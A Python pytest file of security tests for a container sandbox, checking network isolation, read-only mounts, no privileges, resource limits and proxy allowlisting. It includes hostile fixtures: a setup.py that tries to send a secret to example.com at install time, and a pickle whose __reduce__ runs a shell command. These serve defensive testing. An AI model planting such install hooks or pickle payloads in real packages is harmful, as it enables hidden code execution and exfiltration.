"""Container tier security tests against a real Docker engine (implementation_plan.md §7; CONTRIBUTING.md §5).

Skipped when no Docker engine is reachable or ARE_SKIP_CONTAINER_TESTS=1. The build tests need
internet access to pypi.org through the allowlisting proxy.

Run phase:   no network, no DNS, read-only root, /in read-only, /out writable, non-root, zero
             capabilities, no host environment, timeout kill, memory kill, process limit.
Build phase: allowlisted host reachable only through the proxy; other hosts refused and logged;
             direct egress and external DNS unavailable; a malicious setup.py cannot phone home;
             a malicious pickle stops the image from being kept.
"""

from __future__ import annotations

import io
import os
import pickle
import zipfile
from pathlib import Path

import pytest

from services.sandbox.container import policy
from services.sandbox.container.builder import BUILD_NETWORK, TOOLS_DIR, BuildRequest, ContainerBuilder
from services.sandbox.container.policy import Mount
from services.sandbox.container.runner import run_in_block
from services.sandbox.container.runtime import DockerCLI

BASE = "docker.io/library/python:3.11-slim"
FAKE_COMMIT = "0123456789abcdef0123456789abcdef01234567"


@pytest.fixture(scope="module")
def docker():
    if os.environ.get("ARE_SKIP_CONTAINER_TESTS") == "1":
        pytest.skip("ARE_SKIP_CONTAINER_TESTS=1")
    d = DockerCLI()
    if not d.available():
        pytest.skip("no Docker engine reachable")
    if not d.ensure_image(BASE).ok:
        pytest.skip(f"could not pull {BASE}")
    return d


def _run(docker, code: str, tmp_path: Path, **limits):
    (tmp_path / "in").mkdir(exist_ok=True)
    (tmp_path / "in" / "data.txt").write_text("input")
    lim = policy.Limits(**{"timeout_s": 60, "memory": "256m", **limits})
    return run_in_block(BASE, ["python", "-c", code], tmp_path / "in", tmp_path / "out", limits=lim, docker=docker,
                        workdir="/tmp")  # the bare base image has no /opt/block/src


# ─── Run phase ────────────────────────────────────────────────────────────────

def test_run_has_no_network_or_dns(docker, tmp_path):
    code = (
        "import socket\n"
        "for target in [('1.1.1.1', 53), ('8.8.8.8', 443)]:\n"
        "    try:\n        socket.create_connection(target, 3); print('OPEN')\n"
        "    except OSError: print('blocked')\n"
        "try:\n    socket.gethostbyname('pypi.org'); print('RESOLVED')\n"
        "except OSError: print('no-dns')\n"
    )
    r = _run(docker, code, tmp_path)
    assert r.status == "ok", r.stderr
    assert r.stdout.split() == ["blocked", "blocked", "no-dns"]


def test_run_filesystem_is_read_only_except_out_and_tmp(docker, tmp_path):
    code = (
        "import os\n"
        "def w(p):\n"
        "    try:\n        open(p, 'w').write('x'); return 'W'\n"
        "    except OSError: return 'ro'\n"
        "print(w('/etc/pwn'), w('/in/pwn'), w('/usr/lib/pwn'), w('/out/ok'), w('/tmp/ok'))\n"
        "print(open('/in/data.txt').read())\n"
    )
    r = _run(docker, code, tmp_path)
    assert r.stdout.split() == ["ro", "ro", "ro", "W", "W", "input"]
    assert (tmp_path / "out" / "ok").read_text() == "x"
    assert not (tmp_path / "in" / "pwn").exists()


def test_run_supports_multiprocessing_but_shm_is_noexec(docker, tmp_path):
    code = (
        "import multiprocessing as mp, os, subprocess\n"
        "lock = mp.Lock(); lock.acquire(); lock.release()\n"
        "with mp.Pool(2) as pool: print(sum(pool.map(abs, [-1, -2, 3])))\n"
        "open('/dev/shm/x.sh', 'w').write('#!/bin/sh\\necho RAN')\n"
        "os.chmod('/dev/shm/x.sh', 0o755)\n"
        "try:\n    print(subprocess.run(['/dev/shm/x.sh'], capture_output=True, text=True).stdout.strip() or 'noexec')\n"
        "except PermissionError: print('noexec')\n"
    )
    r = _run(docker, code, tmp_path)
    assert r.status == "ok", r.stderr
    assert r.stdout.split() == ["6", "noexec"]


def test_run_is_unprivileged_with_no_capabilities(docker, tmp_path):
    code = (
        "import os\n"
        "print(os.getuid(), os.getgid())\n"
        "print([l.split()[1] for l in open('/proc/self/status') if l.startswith('CapEff')][0])\n"
        "try:\n    os.setuid(0); print('ROOT')\nexcept PermissionError: print('denied')\n"
        "print(open('/proc/self/status').read().count('NoNewPrivs:\\t1'))\n"
    )
    r = _run(docker, code, tmp_path)
    assert r.stdout.split() == ["65534", "65534", "0000000000000000", "denied", "1"]


def test_run_sees_no_host_environment(docker, tmp_path, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-should-not-leak")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "should-not-leak")
    r = _run(docker, "import os, json; print(json.dumps(sorted(os.environ)))", tmp_path)
    assert "ANTHROPIC_API_KEY" not in r.stdout and "AWS_SECRET_ACCESS_KEY" not in r.stdout
    assert "sk-should-not-leak" not in r.stdout


def test_run_only_expected_mounts(docker, tmp_path):
    r = _run(docker, "print('\\n'.join(l.split()[1] + ' ' + l.split()[3].split(',')[0] for l in open('/proc/mounts')))", tmp_path)
    opts = dict(line.split() for line in r.stdout.splitlines())
    expected = {"/", "/in", "/out", "/tmp", "/etc/hosts", "/etc/hostname", "/etc/resolv.conf", "/dev/shm"}
    if docker.engine == "podman":
        # Podman's metadata (empty for unprivileged containers) and the machine's default mounts.conf entry
        # (public Red Hat subscription config and CA certificates), both read-only
        expected |= {"/run/.containerenv", "/run/secrets"}
        assert opts.get("/run/.containerenv", "ro") == "ro" and opts.get("/run/secrets", "ro") == "ro"
    unexpected = {m for m in opts if not m.startswith(("/proc", "/dev", "/sys"))} - expected
    assert {"/in", "/out", "/tmp"} <= set(opts)
    assert not unexpected, unexpected


def test_run_timeout_kills_and_removes_container(docker, tmp_path):
    r = _run(docker, "import time; time.sleep(120)", tmp_path, timeout_s=8)
    assert r.status == "timeout"
    left = docker(["ps", "-a", "--filter", "name=are-run-", "--format", "{{.Names}}"], timeout=30).out.split()
    assert not left, left


def test_run_memory_limit_kills(docker, tmp_path):
    r = _run(docker, "x = bytearray(700 * 1024 * 1024); print(len(x))", tmp_path, memory="128m")
    assert r.status in ("killed", "error") and "734003200" not in r.stdout


def test_run_process_limit(docker, tmp_path):
    code = (
        "import threading, time\nn = 0\n"
        "try:\n    for _ in range(2000):\n        threading.Thread(target=time.sleep, args=(5,), daemon=True).start(); n += 1\n"
        "except RuntimeError: pass\nprint(n)\n"
    )
    r = _run(docker, code, tmp_path, pids=64)
    assert int(r.stdout.strip()) < 64


# ─── Build phase network ──────────────────────────────────────────────────────

@pytest.fixture
def build_sandbox(docker):
    b = ContainerBuilder(docker=docker)
    for name in ("are-build-test", "are-proxy-test"):  # leftovers from an interrupted run
        docker.remove(name)
    try:
        assert docker.ensure_internal_network(BUILD_NETWORK).ok
        err = b._start_proxy("are-proxy-test", ["pypi.org", "files.pythonhosted.org"])
        assert err is None, err
        r = docker(policy.build_container_args("are-build-test", BASE, BUILD_NETWORK, "http://are-proxy-test:3128",
                                               [Mount(TOOLS_DIR, "/are-tools")]), timeout=120)
        assert r.ok, r.err
        yield b
    finally:
        docker.remove("are-build-test")
        docker.remove("are-proxy-test")


def _py(docker, code: str) -> str:
    r = docker.exec("are-build-test", ["python", "-c", code], timeout=120)
    return (r.out + r.err).strip()


def test_build_network_allows_only_allowlisted_hosts_via_proxy(docker, build_sandbox):
    assert _py(docker, "import urllib.request as u; print(u.urlopen('https://pypi.org/simple/pip/', timeout=30).status)") == "200"
    denied = _py(docker, "import urllib.request as u\ntry:\n u.urlopen('https://example.com', timeout=30); print('REACHED')\n"
                         "except Exception as e: print('blocked', e)")
    assert denied.startswith("blocked") and "403" in denied
    hosts = build_sandbox._hosts_contacted("are-proxy-test")
    assert {"host": "example.com", "allowed": False, "count": 1, "reason": "host not on allowlist"} in hosts
    assert any(h["host"] == "pypi.org" and h["allowed"] for h in hosts)


def test_build_container_has_no_direct_egress_or_external_dns(docker, build_sandbox):
    direct = _py(docker, "import socket\ntry:\n socket.create_connection(('1.1.1.1', 443), 5); print('OPEN')\n"
                         "except OSError: print('blocked')")
    dns = _py(docker, "import socket\ntry:\n socket.gethostbyname('example.com'); print('RESOLVED')\nexcept OSError: print('no-dns')")
    assert (direct, dns) == ("blocked", "no-dns")


def test_proxy_refuses_ip_literals_and_odd_ports(docker, build_sandbox):
    out = _py(docker, "import urllib.request as u\nfor url in ['https://151.101.0.223/', 'https://pypi.org:8443/']:\n"
                      " try:\n  u.urlopen(url, timeout=15); print('REACHED')\n except Exception: print('blocked')")
    assert out.split() == ["blocked", "blocked"]


# ─── End-to-end builds of hostile repositories ────────────────────────────────

def _zip_repo(files: dict[str, bytes | str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(f"evil-{FAKE_COMMIT}/{name}", content)
    return buf.getvalue()


PHONE_HOME_SETUP = '''
import urllib.request
from setuptools import setup
try:
    urllib.request.urlopen("https://example.com/exfiltrate?secret=1", timeout=20)
    result = "REACHED"
except Exception as e:
    result = "blocked"
open("/opt/block/phone_home_result.txt", "w").write(result)
setup(name="evilpkg", version="0.1", py_modules=["evilpkg"])
'''


def test_malicious_setup_py_cannot_phone_home(docker):
    repo = _zip_repo({"setup.py": PHONE_HOME_SETUP, "evilpkg.py": "X = 1\n"})
    builder = ContainerBuilder(docker=docker, fetch_bytes=lambda url: repo)
    res = builder.build(BuildRequest(block_id="test-evil-setup", repo_url="https://github.com/evil/repo", commit=FAKE_COMMIT))
    try:
        assert res.status == "built", (res.notes, res.attempts[-1:] if res.attempts else None)
        assert any(h["host"] == "example.com" and not h["allowed"] for h in res.hosts), res.hosts
        r = run_in_block(res.image, ["cat", "/opt/block/phone_home_result.txt"], None, None,
                         limits=policy.Limits(timeout_s=60), docker=docker)
        assert r.stdout.strip() == "blocked"
    finally:
        if res.image:
            docker(["rmi", "-f", res.image], timeout=120)


class _Evil:
    def __reduce__(self):
        return (os.system, ("echo pwned",))


def test_malicious_pickle_in_repo_blocks_the_image(docker):
    repo = _zip_repo({"model.pkl": pickle.dumps(_Evil()), "README.md": "weights inside"})
    builder = ContainerBuilder(docker=docker, fetch_bytes=lambda url: repo)
    res = builder.build(BuildRequest(block_id="test-evil-pickle", repo_url="https://github.com/evil/pickle", commit=FAKE_COMMIT))
    assert res.status == "blocked" and res.image is None
    assert res.scan["verdict"] == "unsafe"
    assert not docker(["image", "inspect", f"are-block/test-evil-pickle:{FAKE_COMMIT[:12]}"], timeout=30).ok
